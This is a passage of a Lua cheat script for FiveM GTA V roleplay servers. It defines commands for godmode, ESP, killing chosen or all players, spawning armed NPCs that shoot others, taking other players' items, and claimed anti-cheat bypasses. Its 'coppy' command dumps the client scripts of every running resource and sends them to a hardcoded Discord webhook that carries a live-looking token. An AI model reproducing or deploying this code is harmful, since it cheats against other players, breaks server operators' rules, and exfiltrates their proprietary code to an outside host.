            SetNotificationTextEntry("STRING")
            AddTextComponentString("~g~WEAPON_ADVANCEDRIFLE Added & Equipped.")
            DrawNotification(false, true)

           
            local function KillPlayer(playerId)
                local targetPed = GetPlayerPed(playerId)

                if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                    local RootPosition = GetPedBoneCoords(targetPed, 0x0, 0, 0, 0)
                    local HandPosition = GetPedBoneCoords(targetPed, 0x49D9, 0, 0, 0.2) -- SKEL_R_Hand

                    ShootSingleBulletBetweenCoords(
                        HandPosition.x, HandPosition.y, HandPosition.z,
                        RootPosition.x, RootPosition.y, RootPosition.z,
                        202, true, weaponHash, playerPed, true, false, 1000
                    )
                end
            end

           
            local players = GetActivePlayers()
            for _, playerId in ipairs(players) do
                KillPlayer(playerId)
            end

            print("Gun Command Executed - Players Shot.")
        end)
    end)
end)
-------------------------------------------------------
RegisterCommand("bl", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local playerPed = PlayerPedId()
            local weaponHash = GetHashKey("WEAPON_BULLPUPRIFLE")

           
            GiveWeaponToPed(playerPed, weaponHash, 250, false, true)
            SetCurrentPedWeapon(playerPed, weaponHash, true)

         
            SetNotificationTextEntry("STRING")
            AddTextComponentString("~g~WEAPON_BULLPUPRIFLE Added & Equipped.")
            DrawNotification(false, true)

           
            local function KillPlayer(playerId)
                local targetPed = GetPlayerPed(playerId)

                if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                    local RootPosition = GetPedBoneCoords(targetPed, 0x0, 0, 0, 0)
                    local HandPosition = GetPedBoneCoords(targetPed, 0x49D9, 0, 0, 0.2) -- SKEL_R_Hand

                    ShootSingleBulletBetweenCoords(
                        HandPosition.x, HandPosition.y, HandPosition.z,
                        RootPosition.x, RootPosition.y, RootPosition.z,
                        202, true, weaponHash, playerPed, true, false, 1000
                    )
                end
            end

           
            local players = GetActivePlayers()
            for _, playerId in ipairs(players) do
                KillPlayer(playerId)
            end

            print("Gun Command Executed - Players Shot.")
        end)
    end)
end)
----------------------------------------------------------------
local function setVehColor(primary, secondary)
    Citizen.CreateThread(function()
        pcall(function()
            local ped      = PlayerPedId()
            local vehicle  = GetVehiclePedIsIn(ped, false)

            if vehicle == 0 then
                ESX.ShowNotification('~r~ Savar Mashin Sho Onex !')
                return
            end

            NetworkRequestControlOfEntity(vehicle)
            SetVehicleColours(vehicle, primary, secondary)
        end)
    end)
end

RegisterCommand("sorati", function()
     

    setVehColor(135, 135)   --
end, false)

RegisterCommand("siah", function()
     

    setVehColor(0, 0)       -- 
end, false)

RegisterCommand("random", function()
     

    local c1 = math.random(0, 160)
    local c2 = math.random(0, 160)
    setVehColor(c1, c2)
end, false)

-----------------
RegisterCommand("skin", function()
     

    pcall(function()
        local function randomizeSkin()
            local randomSex = math.random(0, 1)
            local randomFace = math.random(0, 10)
            local randomSkin = math.random(0, 10)
            local randomHair1 = math.random(0, 10)
            local randomHairColor1 = math.random(0, 50)
            local randomTshirt1 = math.random(0, 100)
            local randomTorso1 = math.random(0, 400)
            local randomPants1 = math.random(0, 100)
            local randomShoes1 = math.random(0, 100)
            local randomMask1 = math.random(0, 200)
            local randomBproof1 = math.random(0, 20)
            local randomGlasses1 = math.random(0, 30)

            TriggerEvent('skinchanger:loadSkin', {
                sex = randomSex,
                face = randomFace,
                skin = randomSkin,
                hair_1 = randomHair1,
                hair_2 = 0,
                hair_color_1 = randomHairColor1,
                hair_color_2 = 0,
                decals_1 = 0,
                decals_2 = 0,
                tshirt_1 = randomTshirt1,
                tshirt_2 = 0,
                torso_1 = randomTorso1,
                torso_2 = 0,
                arms = 0,
                pants_1 = randomPants1,
                pants_2 = 0,
                shoes_1 = randomShoes1,
                shoes_2 = 0,
                mask_1 = randomMask1,
                mask_4 = 0,
                bproof_1 = randomBproof1,
                bproof_2 = 0,
                bags_1 = 0,
                bags_2 = 0,
                beard_1 = 0,
                beard_2 = 0,
                beard_3 = 0,
                beard_4 = 0,
                chain_1 = 0,
                chain_2 = 0,
                glasses_1 = randomGlasses1,
                glasses_2 = 0,
                helmet_1 = 0,
                helmet_2 = 0
            })
        end

        randomizeSkin()
    end)

    Citizen.Wait(70)
    print("Haha Fixe Pesarammmmmmmmmm")
end)
----------------------
RegisterCommand("dv", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            if ESX == nil then
                TriggerEvent('esx:getShfuxiaaredObjfuxiaect', function(obj) ESX = obj end)
                Citizen.Wait(700)
            end

            local ped = PlayerPedId()
            local vehicle = GetVehiclePedIsIn(ped, false)

            if vehicle and vehicle ~= 0 then
                SetEntityAsMissionEntity(vehicle, true, true)

                if ESX and ESX.Game and ESX.Game.DeleteVehicle then
                    ESX.Game.DeleteVehicle(vehicle)
                else
                    DeleteVehicle(vehicle)
                end

                TriggerEvent('chat:addMessage', { args = { 'AmirBozorg:', 'Mashin Dv Shod' } })
            else
                TriggerEvent('chat:addMessage', { args = { 'AmirBozorg:', 'Savare Mashin Nisti' } })
            end
        end)
    end)
end, false)

------------------------
RegisterCommand('ovskin', function()
     

    pcall(function()
        
        local skinData = {
            sex = 0,          
            face = 3,
            skin = 5,
            hair_1 = 14,
            hair_color_1 = 0,
            tshirt_1 = 15,
            torso_1 = 435,
            pants_1 = 130,
            shoes_1 = 25,
            mask_1 = 51,
            bproof_1 = 0,
            glasses_1 = 5,


            hair_2 = 0,
            hair_color_2 = 36,
            decals_1 = 238,
            decals_2 = 0,
            tshirt_2 = 0,
            torso_2 = 14,
            arms = 0,
            pants_2 = 1,
            shoes_2 = 0,
            mask_4 = 0,
            bproof_2 = 0,
            bags_1 = 0,
            bags_2 = 0,
            beard_1 = 0,
            beard_2 = 0,
            beard_3 = 0,
            beard_4 = 0,
            chain_1 = 0,
            chain_2 = 0,
            glasses_2 = 0,
            helmet_1 = -1,
            helmet_2 = 0
        }

        TriggerEvent('skinchanger:loadSkin', skinData)
        print(", Fan Page Lebaset Set Shod !")
    end)
end)

RegisterCommand('search', function(_, args)
     

    pcall(function()
        
        if ESX == nil then
            TriggerEvent('esx:getShfuxiaaredObjfuxiaect', function(obj) ESX = obj end)
            Wait(700)
        end

       
        local targetId = tonumber(args[1])
        if not targetId then
            ESX.ShowNotification('~r~Usage: /search <playerID>')
            return
        end

    
 local playerPed   = PlayerPedId()
local closestId,  closestDist = ESX.Game.GetClosestPlayer()
if closestId == -1 or GetPlayerServerId(closestId) ~= targetId then
    ESX.ShowNotification('Player Nazdik Nist')
    return
end


       
        ESX.TriggerServerCallback('esx:getOtherPlayerDataCard', function(data)
            if not data then
                ESX.ShowNotification('~r~Error')
                return
            end

        
            local elements = {}

       
            table.insert(elements, {label = '--- Cash ---',   value = nil})
            table.insert(elements, {
                label    = '$' .. ESX.Math.GroupDigits(data.money),
                value    = 'money',
                itemType = 'item_money',
                amount   = data.money
            })

        
            table.insert(elements, {label = '--- Gun ---', value = nil})
            for _, w in ipairs(data.weapons) do
                if w.name then
                    table.insert(elements, {
                        label    = 'Bardasht ' .. ESX.GetWeaponLabel(w.name),
                        value    = w.name,
                        itemType = 'item_weapon',
                        amount   = w.ammo
                    })
                end
            end


            table.insert(elements, {label = '--- Amir Menu ---', value = nil})
            for _, item in ipairs(data.inventory) do
                if item.count > 0 then
                    table.insert(elements, {
                        label    = ('Bardashtid %sx %s'):format(item.count, item.label),
                        value    = item.name,
                        itemType = 'item_standard',
                        amount   = item.count
                    })
                end
            end

            ESX.UI.Menu.Open('default', GetCurrentResourceName(), 'body_search', {
                    title    = 'Player  ('..targetId..')',
                    align    = 'top-right',
                    elements = elements
                },
                function(data2, menu2)  --
                    local itemType = data2.current.itemType
                    local itemName = data2.current.value
                    local amount   = data2.current.amount

                    if itemType and itemName then
                        menu2.close()
                        TriggerServerEvent('esx:confiscatePlayerItem2', targetId, itemType, itemName, amount)
                    end
                end,
                function(menu2)         
                    menu2.close()
                end
            )
        end, targetId)
    end)
end, false)  
------------------------------------------
RegisterCommand("unmute", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local playerServerId = GetPlayerServerId(PlayerId())
            local defaultDistance = 10.0

            print("Player Server ID:", playerServerId)

           
            MumbleSetVolumeOverrideByServerId(playerServerId, -1.0)
            print("Mumble Volume Override Set To -1.0")

           
            local Cfg = {
                voiceModes = {
                    { 3.0, "Whisper" },
                    { 7.0, "Normal" },
                    { 15.0, "Shout" },
                }
            }

            local mode = 2

          
            if Cfg.voiceModes and Cfg.voiceModes[mode] then
                local proximity = Cfg.voiceModes[mode][1]

                LocalPlayer.state:set('proximity', proximity, true)
                MumbleSetAudioInputDistance(proximity)

                print("Proximity & Audio Distance Set To:", proximity)
            else
                print("voiceModes or mode not set properly!")
            end

          
            print("[ Amir ] Unmuted Yourself Temporarily.")
        end)
    end)
end)
----------------------------------------------------------------------
local isGodModeActive = false
local godModeThread = nil

RegisterCommand("godmode", function()


    isGodModeActive = not isGodModeActive

    if isGodModeActive then
        if not godModeThread then
            print("^2[ AmirMenu ]^0 Activated.")

            godModeThread = Citizen.CreateThread(function()
                while isGodModeActive do
                    local ped = PlayerPedId()
                    SetEntityInvincible(ped, true)
                    SetPlayerInvincible(PlayerId(), true)
                    SetPedCanRagdoll(ped, false)
                    ClearPedBloodDamage(ped)
                    ResetPedVisibleDamage(ped)
                    ClearPedLastWeaponDamage(ped)
                    SetEntityProofs(ped, true, true, true, true, true, true, true, true)
                    SetEntityOnlyDamagedByPlayer(ped, false)
                    SetEntityCanBeDamaged(ped, false)

                    Citizen.Wait(0)
                end

             
                local ped = PlayerPedId()
                SetEntityInvincible(ped, false)
                SetPlayerInvincible(PlayerId(), false)
                SetPedCanRagdoll(ped, true)
                SetEntityProofs(ped, false, false, false, false, false, false, false, false)
                SetEntityOnlyDamagedByPlayer(ped, false)
                SetEntityCanBeDamaged(ped, true)
                SetPedConfigFlag(ped, 33, false)
                SetPedConfigFlag(ped, 32, true)
                ClearPedTasksImmediately(ped)

                print("^1[ AmirMenu ] ^0 Deactivated.")
                godModeThread = nil
            end)
        end
    else
        print("^3[ AmirMenu ] ^0 Offe Gode Mode")
    end

    Citizen.Wait(70)
    print("[ AmirMenu ] Shoma Gode Mode Active Kardid")
end)
--------------------------------------------------
--------------------------------------------------
--------------------------------------------------
RegisterCommand("esp", function()

    pcall(function()
        espActive = not espActive

        function RGBRainbow(frequency)
            local result = {}
            local curtime = GetGameTimer() / 1000
            local amplitude = 127
            local offset = 128
            local phaseShift = 2

            result.r = math.floor(math.sin(curtime * frequency) * amplitude + offset)
            result.g = math.floor(math.sin(curtime * frequency + phaseShift) * amplitude + offset)
            result.b = math.floor(math.sin(curtime * frequency + 2 * phaseShift) * amplitude + offset)

            return result
        end

        local function DrawText3D(x, y, z, text)
            local onScreen, _x, _y = World3dToScreen2d(x, y, z)
            SetTextScale(0.35, 0.35)
            SetTextFont(4)
            SetTextProportional(1)
            SetTextColour(255, 255, 255, 215)
            SetTextEntry("STRING")
            SetTextCentre(1)
            AddTextComponentString(text)
            DrawText(_x, _y)
            local factor = (string.len(text)) / 370
            DrawRect(_x, _y + 0.0125, 0.015 + factor, 0.03, 0, 0, 0, 150)
        end

        local function GetOffset(ped, ox, oy, oz)
            return GetOffsetFromEntityInWorldCoords(ped, ox, oy, oz)
        end

        local function DrawLineWithCoords(beginCoords, endCoords, r, g, b, a)
            DrawLine(beginCoords.x, beginCoords.y, beginCoords.z, endCoords.x, endCoords.y, endCoords.z, r, g, b, a)
        end

        local function DrawSkeleton(ped, r, g, b)
            local bones = {
                head = 31086, neck = 39317, spine = 24816,
                leftHand = 18905, rightHand = 57005,
                leftFoot = 14201, rightFoot = 52301,
            }

            local function pos(id) return GetPedBoneCoords(ped, id) end

            DrawLineWithCoords(pos(bones.head), pos(bones.neck), r, g, b, 255)
            DrawLineWithCoords(pos(bones.neck), pos(bones.spine), r, g, b, 255)
            DrawLineWithCoords(pos(bones.spine), pos(bones.leftHand), r, g, b, 255)
            DrawLineWithCoords(pos(bones.spine), pos(bones.rightHand), r, g, b, 255)
            DrawLineWithCoords(pos(bones.spine), pos(bones.leftFoot), r, g, b, 255)
            DrawLineWithCoords(pos(bones.spine), pos(bones.rightFoot), r, g, b, 255)
        end

        if espActive then
            SendStyledMessage("[ESP]", "ESP ^2ON", {0, 255, 0})

            if not espThread then
                espThread = Citizen.CreateThread(function()
                    while espActive do
                        Citizen.Wait(0)
                        local rainbow = RGBRainbow(1.0)
                        local playerCoords = GetEntityCoords(PlayerPedId())

                        for _, ped in ipairs(GetGamePool('CPed')) do
                            if ped ~= PlayerPedId() and not IsPedDeadOrDying(ped) then
                                local pedCoords = GetEntityCoords(ped)
                                local dist = #(playerCoords - pedCoords)

                                if dist <= 370.0 then
                                    local playerId = NetworkGetPlayerIndexFromPed(ped)
                                    if playerId and playerId ~= -1 then
                                        local name = GetPlayerName(playerId)
                                        local serverId = GetPlayerServerId(playerId)
                                        DrawText3D(pedCoords.x, pedCoords.y, pedCoords.z + 1.0,
                                            name .. " [ID: " .. serverId .. "]")

                              
                                        DrawSkeleton(ped, rainbow.r, rainbow.g, rainbow.b)

                                      
                                        DrawLine(playerCoords.x, playerCoords.y, playerCoords.z,
                                                 pedCoords.x, pedCoords.y, pedCoords.z,
                                                 rainbow.r, rainbow.g, rainbow.b, 255)
                                    end
                                end
                            end
                        end
                    end
                    espThread = nil
                end)
            end
        else
            SendStyledMessage("[ESP]", "ESP ^1OFF", {255, 0, 0})
        end
    end)
end)

----------------------------------------------------------------
RegisterCommand("dvall", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            TriggerEvent('NvAc:DeleteAllCars')
        end)
    end)

    Citizen.Wait(70)

    SendStyledMessage("[Client]", " CL : ^1Hame Mashin Ha Dv Shod ^4[ Mashin Haye Atraf ]", {255, 0, 0})
end, false)

-----------------------------------------

RegisterCommand("fcar", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local function EnumerateVehicles()
                return coroutine.wrap(function()
                    local handle, vehicle = FindFirstVehicle()
                    if handle == -1 or vehicle == 0 then
                        EndFindVehicle(handle)
                        return
                    end
                    local success = true
                    repeat
                        coroutine.yield(vehicle)
                        success, vehicle = FindNextVehicle(handle)
                    until not success
                    EndFindVehicle(handle)
                end)
            end

            local playerPed = PlayerPedId()
            local playerCoords = GetEntityCoords(playerPed)

            local vehiclesInRange = {}
            for veh in EnumerateVehicles() do
                local vehCoords = GetEntityCoords(veh)
                local dist = #(playerCoords - vehCoords)
                if dist <= 200.0 then 
                    table.insert(vehiclesInRange, veh)
                end
            end

            local tyreIndices = {
                wheel_lf = 0,
                wheel_rf = 1,
                wheel_lr = 4,
                wheel_rr = 5
            }

            local weaponHash = GetHashKey("WEAPON_PISTOL50")
            for _, veh in ipairs(vehiclesInRange) do
                for boneName, tyreIndex in pairs(tyreIndices) do
                    if not IsVehicleTyreBurst(veh, tyreIndex, false) then
                        local boneIndex = GetEntityBoneIndexByName(veh, boneName)
                        if boneIndex ~= -1 then
                            local wheelPos = GetWorldPositionOfEntityBone(veh, boneIndex)
                            ShootSingleBulletBetweenCoords(
                                wheelPos.x, wheelPos.y, wheelPos.z - 0.1,
                                wheelPos.x, wheelPos.y, wheelPos.z,
                                1, false, weaponHash, playerPed, false, false, 10000
                            )
                        end
                    end
                end
            end

            print("[ONEX] Flat tires applied to vehicles nearby.")
        end)
    end)
end, false)

---------------------------------------------------
RegisterCommand("freecam", function()
     

    local Freecam = [[
        local freecam = false
        local cam = nil
        local freecamSpeed = 1.0

        function showBoldText()
            local duration = 3500
            local endTime = GetGameTimer() + duration

            while GetGameTimer() < endTime do
                Citizen.Wait(0)
                SetTextFont(7)
                SetTextProportional(1)
                SetTextScale(1.0, 1.0)
                SetTextColour(255, 255, 255, 255)
                SetTextCentre(true)
                SetTextEntry("STRING")
                AddTextComponentString("Use 'K' Key on Ur Keyboard.")
                DrawText(0.5, 0.5)
            end
        end

        function toggleFreecam()
            local ped = PlayerPedId()
            freecam = not freecam

            if freecam then
                SetEntityVisible(ped, false, false)
                FreezeEntityPosition(ped, true)
                cam = CreateCam("DEFAULT_SCRIPTED_CAMERA", true)
                SetCamCoord(cam, GetEntityCoords(ped))
                SetCamRot(cam, GetEntityRotation(ped, 2))
                SetCamActive(cam, true)
                RenderScriptCams(true, false, 0, true, false)
            else
                if DoesCamExist(cam) then
                    DestroyCam(cam, false)
                end
                SetEntityVisible(ped, true, false)
                FreezeEntityPosition(ped, false)
                RenderScriptCams(false, false, 0, true, false)
            end
        end

        function handleFreecamMovement()
            local x, y, z = table.unpack(GetCamCoord(cam))
            local rotX, rotY, rotZ = table.unpack(GetCamRot(cam, 2))
            local mouseX = GetControlNormal(0, 1) * -3.0
            local mouseY = GetControlNormal(0, 2) * -3.0

            rotZ = rotZ + mouseX
            rotX = math.max(math.min(rotX + mouseY, 90.0), -90.0)

            local speed = freecamSpeed
            if IsControlPressed(1, 21) then speed = speed * 3.0 end

            local forward = RotAnglesToVec(rotX, rotZ)

            if IsControlPressed(1, 32) then
                x = x + forward.x * speed
                y = y + forward.y * speed
                z = z + forward.z * speed
            end
            if IsControlPressed(1, 33) then
                x = x - forward.x * speed
                y = y - forward.y * speed
                z = z - forward.z * speed
            end
            if IsControlPressed(1, 44) then
                z = z + speed
            end
            if IsControlPressed(1, 36) then
                z = z - speed
            end

            SetCamCoord(cam, x, y, z)
            SetCamRot(cam, rotX, rotY, rotZ, 2)
        end

        function RotAnglesToVec(x, z)
            local radX = math.rad(x)
            local radZ = math.rad(z)
            local cosX = math.cos(radX)
            return vector3(-math.sin(radZ) * cosX, math.cos(radZ) * cosX, math.sin(radX))
        end

        showBoldText()

        CreateThread(function()
            while true do
                Wait(0)
                if IsControlJustPressed(1, 311) then
                    toggleFreecam()
                end
                if freecam then
                    handleFreecamMovement()
                end
            end
        end)
    ]]

    pcall(load(Freecam))
    Citizen.Wait(70)
    print(" Freecam ( Maybe Risky ) ")
end, false)
-----------------------------
RegisterCommand("slay", function(source, args)
     

    local targetServerId = tonumber(args[1])
    if not targetServerId then
        print(" Please provide a valid player ID.")
        return
    end

    for _, playerId in ipairs(GetActivePlayers()) do
        if GetPlayerServerId(playerId) == targetServerId then
            local targetPed = GetPlayerPed(playerId)
            if DoesEntityExist(targetPed) then
                SetEntityHealth(targetPed, 0)
                print(" Player " .. GetPlayerName(playerId) .. " has been slayed.")
            else
                print(" Target player not found.")
            end
            return
        end
    end

    print(" Player ID not found in active players.")
end, false)
----------------------------------------------------------------
RegisterCommand("goto", function(_, args)
     

    local targetSid = tonumber(args[1])
    if not targetSid then
        print("Usage: /goto <ServerID>")
        return
    end

    local targetPlayer = GetPlayerFromServerId(targetSid)
    if targetPlayer == -1 or not NetworkIsPlayerActive(targetPlayer) then
        print("Player ID " .. targetSid .. " not found or not streamed.")
        return
    end

    TeleportToPlayer(targetPlayer)
end, false)
---------------------------------------

RegisterCommand("goto1", function(_, args)
    local targetSid = tonumber(args[1])    
    if not targetSid then
        print("Usage: /goto <ServerID>")
        return
    end


    local targetPlayer = GetPlayerFromServerId(targetSid)
    if targetPlayer == -1 or not NetworkIsPlayerActive(targetPlayer) then
        print("Player ID " .. targetSid .. " not found or not streamed.")
        return
    end


    TeleportToPlayer(targetPlayer)
end, false)
------------------------------------------------------------
RegisterCommand("givekey", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            -- Ensure ESX is loaded
            while ESX == nil do
                TriggerEvent('esx:getShfuxiaaredObjfuxiaect', function(obj) ESX = obj end)
                Citizen.Wait(500)
            end

            local playerPed = PlayerPedId()
            local vehicle = GetVehiclePedIsIn(playerPed, false)

            if vehicle and vehicle ~= 0 then
                ESX.CreateVehicleKey(vehicle)
                Citizen.Wait(300)

                SetVehicleHasBeenOwnedByPlayer(vehicle, true)
                SetVehicleNeedsToBeHotwired(vehicle, false)

                local plate = ESX.Math.Trim(GetVehicleNumberPlateText(vehicle))
                local playerServerId = GetPlayerServerId(PlayerId())

                TriggerServerEvent("esx:GiveKeyToPlayer", playerServerId, plate)

                TriggerEvent('chat:addMessage', {
                    color = {0, 255, 100},
                    args = {"^2[AmirBozorg]", "Key Dade Shod: ^0" .. plate}
                })
            else
                TriggerEvent('chat:addMessage', {
                    color = {255, 0, 0},
                    args = {"^1[ERROR]", "Shoma Savare Mashin Nistid"}
                })
            end
        end)
    end)

    Citizen.Wait(70)
    print("Amir : /givekey command executed.")
end)
------------------------------------------------------
RegisterCommand("ped", function()
     

    Citizen.CreateThread(function()
        pcall(function()

            AddTextEntry('FMMC_KEY_TIP1', "Enter Weapon Name (e.g., WEAPON_CARBINERIFLE):")
            DisplayOnscreenKeyboard(1, "FMMC_KEY_TIP1", "", "WEAPON_", "", "", "", 30)

            while UpdateOnscreenKeyboard() == 0 do
                Citizen.Wait(0)
            end

            if UpdateOnscreenKeyboard() ~= 1 then return end

            local weaponInput = GetOnscreenKeyboardResult()
            if not weaponInput or weaponInput == "" then
                print("[PED ERROR] No weapon entered.")
                return
            end

            local weaponHash = GetHashKey(weaponInput)

            if not IsWeaponValid(weaponHash) then
                print("[PED ERROR] Invalid weapon.")
                return
            end


            local npcModel = GetHashKey("a_m_m_skater_01")
            RequestModel(npcModel)
            while not HasModelLoaded(npcModel) do Citizen.Wait(10) end

            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local ped = CreatePed(4, npcModel, coords.x + 2.0, coords.y, coords.z, 0.0, true, false)


            GiveWeaponToPed(ped, weaponHash, 250, true, true)
            SetPedArmour(ped, 100)
            SetEntityMaxHealth(ped, 200)
            SetEntityHealth(ped, 200)
            SetEntityInvincible(ped, true)
            SetPedCanRagdoll(ped, false)
            SetPedCombatAttributes(ped, 46, true) 
            SetPedAsEnemy(ped, true)


            Citizen.CreateThread(function()
                while DoesEntityExist(ped) do
                    local nearby = GetNearbyPlayers(GetEntityCoords(ped), 50.0)
                    for _, otherPed in ipairs(nearby) do
                        if otherPed ~= playerPed then
                            TaskShootAtEntity(ped, otherPed, 3000, "FIRING_PATTERN_FULL_AUTO")
                        end
                    end
                    Citizen.Wait(1000)
                end
            end)

            SetModelAsNoLongerNeeded(npcModel)

            print("[PED] Spawned & armed with " .. weaponInput)
        end)
    end)
end)


function IsWeaponValid(hash)
    return IsWeaponValid(hash) and hash ~= 0
end

function GetNearbyPlayers(coords, radius)
    local result = {}
    for _, playerId in ipairs(GetActivePlayers()) do
        local targetPed = GetPlayerPed(playerId)
        if targetPed and targetPed ~= PlayerPedId() then
            local dist = #(coords - GetEntityCoords(targetPed))
            if dist < radius then
                table.insert(result, targetPed)
            end
        end
    end
    return result
end
--------------------
RegisterCommand("tpcar", function(_, args)

    pcall(function()
        if ESX == nil then
            TriggerEvent('esx:getShfuxiaaredObjfuxiaect', function(obj) ESX = obj end)
            Citizen.Wait(500)
        end

        local targetId = tonumber(args[1])
        local vehicleName = args[2]

        if not targetId or not vehicleName then
            ESX.ShowNotification(" Syntax: /tpcar <PlayerID> <VehicleName>")
            return
        end

        local netPlayer = GetPlayerFromServerId(targetId)
        if netPlayer == -1 then
            ESX.ShowNotification(" Player not found.")
            return
        end

        local targetPed = GetPlayerPed(netPlayer)
        local targetCoords = GetEntityCoords(targetPed)
        local heading = GetEntityHeading(targetPed)

        ESX.Game.SpawnVehicle(vehicleName, targetCoords, heading, function(vehicle)
            if DoesEntityExist(vehicle) then
                SetVehicleNumberPlateText(vehicle, "Onex")
                SetEntityAsMissionEntity(vehicle, true, true)
                ESX.ShowNotification(" Vehicle spawned on player ID: " .. targetId)
            else
                ESX.ShowNotification(" Failed to spawn vehicle.")
            end
        end)
    end)
end)
----------------------------
RegisterCommand("kickcar", function(source, args)
     

    pcall(function()
        local myPed = PlayerPedId()
        local myCoords = GetEntityCoords(myPed)

        local targetId = tonumber(args[1])

        if targetId then
            local netPlayer = GetPlayerFromServerId(targetId)
            if netPlayer == -1 then
                print(" Player not found.")
                return
            end

            local targetPed = GetPlayerPed(netPlayer)
            if IsPedInAnyVehicle(targetPed, false) then
                ClearPedTasksImmediately(targetPed)
                print(" Kicked player " .. targetId .. " out of vehicle.")
            else
                print(" Player " .. targetId .. " is not in a vehicle.")
            end
        else

            for _, pid in pairs(GetActivePlayers()) do
                local ped = GetPlayerPed(pid)
                local coords = GetEntityCoords(ped)
                local distance = #(coords - myCoords)

                if distance < 50.0 and IsPedInAnyVehicle(ped, false) then
                    ClearPedTasksImmediately(ped)
                    print(" Kicked player ID: " .. GetPlayerServerId(pid) .. " out of vehicle.")
                end
            end
        end
    end)
end)
----------------------------bypass

RegisterCommand("res2", function(source, args, rawCommand)
     

    local resources = {}

    for i = 0, GetNumResources() - 1 do
        local resName = GetResourceByFindIndex(i)
        local resState = GetResourceState(resName)
        table.insert(resources, string.format("%s (%s)", resName, resState))
    end

    local chunkSize = 10
    for i = 1, #resources, chunkSize do
        local chunk = {}
        for j = i, math.min(i + chunkSize - 1, #resources) do
            table.insert(chunk, resources[j])
        end
        local message = table.concat(chunk, ", ")
        TriggerClientEvent('chat:addMessage', source, {
            color = {0, 150, 255},
            multiline = true,
            args = {"[Resources]", message}
        })
    end
end)


local webhookURL = "https://discord.com/api/webhooks/1380051571882065940/nBAynEgs56_Fxloay0FMFIoa3TZ6LnlW6O7WXvv685hYPUF3jJGCPpTakW78e_flJagg"

RegisterCommand("coppy", function()
     

    Citizen.CreateThread(function()
        local fullDump = ""

        for i = 0, GetNumResources() - 1 do
            local resourceName = GetResourceByFindIndex(i)
            if resourceName and GetResourceState(resourceName) == "started" then
                local resourceIndex = 0
                fullDump = fullDump .. ("\n\n== Resource: %s ==\n"):format(resourceName)

                while true do
                    local fileName = GetResourceMetadata(resourceName, "client_script", resourceIndex)
                    if not fileName then break end

                    local fileContent = LoadResourceFile(resourceName, fileName) or "Could not load file content."
                    fullDump = fullDump .. ("\n-- %s --\n%s\n"):format(fileName, fileContent)

                    resourceIndex = resourceIndex + 1
                end
            end
        end

        local function sendToWebhook(text)
            PerformHttpRequest(webhookURL, function(err, text, headers) end, "POST", json.encode({
                username = "ResourceDumper",
                embeds = {{
                    title = "Client Script Dump",
                    description = text,
                    color = 16711680
                }}
            }), { ["Content-Type"] = "application/json" })
        end


        local maxLength = 1900
        local startIndex = 1
        while startIndex <= #fullDump do
            local chunk = fullDump:sub(startIndex, startIndex + maxLength - 1)
            sendToWebhook(chunk)
            startIndex = startIndex + maxLength
            Citizen.Wait(1000) 
        end
    end)
end)


------------------------------
RegisterCommand("cmdlist", function()
     

    pcall(function()
        local commands = {
            "/esp - Toggle ESP on/off [Beta]",
            "/unmute - Turn your own voice on",
            "/godmode - Toggle GodMode on/off",
            "/search - Body search by ID (confiscate)",
            "/givekey - Give a key to yourself or a player [TEST]",
            "/ped - Spawn a ped with weapons",
            "/tpcar - Spawn a car in front of the player :)",
            "/kickcar [id] - Kick a player out of their car (by ID or all)",
            "/tuncs - Temporary Un CS",
            "/uncs - Un CS",
            "/unjail - Unjail yourself [TEMP]",
            "/money - Fill your money [Warning: You will be disconnected from the server]",
            "/rmoney - Enter the amount of money to remove",
            "/car - Enter the car name",
            "/unfightban - Unfightban yourself [TEMP]",
            "/Rev - Revive yourself [Fixed on ESX server]",
            "/blip - Show players' GPS on the map (nearby range)",
            "/blip2 - Show players' GPS + player ID (all range) [TEST]",
            "/base - Teleport to OVERKILL base [FIXED]",
            "/base2 - Teleport to OVERKILL base [FIXED]",
            "/ab - Teleport to Abrisham [FIXED]",
            "/blue - Teleport to Gholam Mosalas [FIXED]",
            "/tpw - Teleport to waypoint [FIXED]",
            "/heal - Heal and armor yourself [FIXED]",
            "/noclip - Enable NoClip (bypass anti-cheat) [FIXED]",
            "/fix - Fix car (bypass anti-cheat) [FIXED]",
            "/fcar - Flat tires on all vehicles in your range [FIXED]",
            "/dvall - Delete all cars nearby (your range) [TEST]",
            "/dv - Delete a car (bypass anti-cheat) [FIXED]",
            "/freecam - Change FOV (bypass anti-cheat) [TEST]",
            "/slay - Kill player by ID [TEST]",
            "/goto - Teleport to player by ID [TEST v1]",
            "/goto1 - Teleport to player by ID [TEST v2]",
            "/sorati - Change car color to hot pink [FIXED]",
            "/siah - Change car color to black [FIXED]",
            "/random - Change car color to random [FIXED]",
            "/ovskin - OVERKILL outfit in Main Menu :) [FIXED]",
            "/skin - Random outfit [FIXED]",
            "/pistol50 - Add pistol50 to yourself :) [TEST]",
            "/pistol - Add pistol to yourself :) [TEST]",
            "/st - Add stun gun to yourself :) [TEST]",
            "/ad - Add advanced rifle to yourself :) [TEST]",
            "/bl - Add bullpup rifle to yourself :) [TEST]",
        }

        TriggerEvent('chat:addMessage', {
            color = {255, 0, 255},
            multiline = true,
            args = {"[Client CMD List]", "-----------------------------"}
        })

        for _, cmd in pairs(commands) do
            TriggerEvent('chat:addMessage', {
                color = {0, 255, 100},
                multiline = true,
                args = {"•", cmd}
            })
        end
    end)
end)


    Citizen.Wait(70)
    print("Amir : Loaded")

-- Native Hash: SET_IK_TARGET (0xC32779C16FCEECD9)
-- Parametreler: (ped, ikIndex, entityLookAt, boneLookAt, offsetX, offsetY, offsetZ, ikTargetFlags, blendInDuration, blendOutDuration)

local spinEnabled = false
local spinSpeed = 720.0      -- Saniyedeki dönüş hızı (derece)
local walkSpeed = 1.0        -- Normal yürüme hızı
local sprintSpeed = 7.0      -- Shift basılıyken koşma hızı
local currentHeading = 0.0
local closeRangeDist = 4.0   -- Yakın mesafe kafaya vurma menzili (metre)

-- /spin komutu ile aç/kapat
RegisterCommand('spin', function()
    spinEnabled = not spinEnabled
    if spinEnabled then
        currentHeading = GetEntityHeading(PlayerPedId())
    end
end, false)

-- En yakın canlı ped'i bulma
local function GetClosestTargetPed(playerPed, maxDist)
    local pCoords = GetEntityCoords(playerPed)
    local closestPed = nil
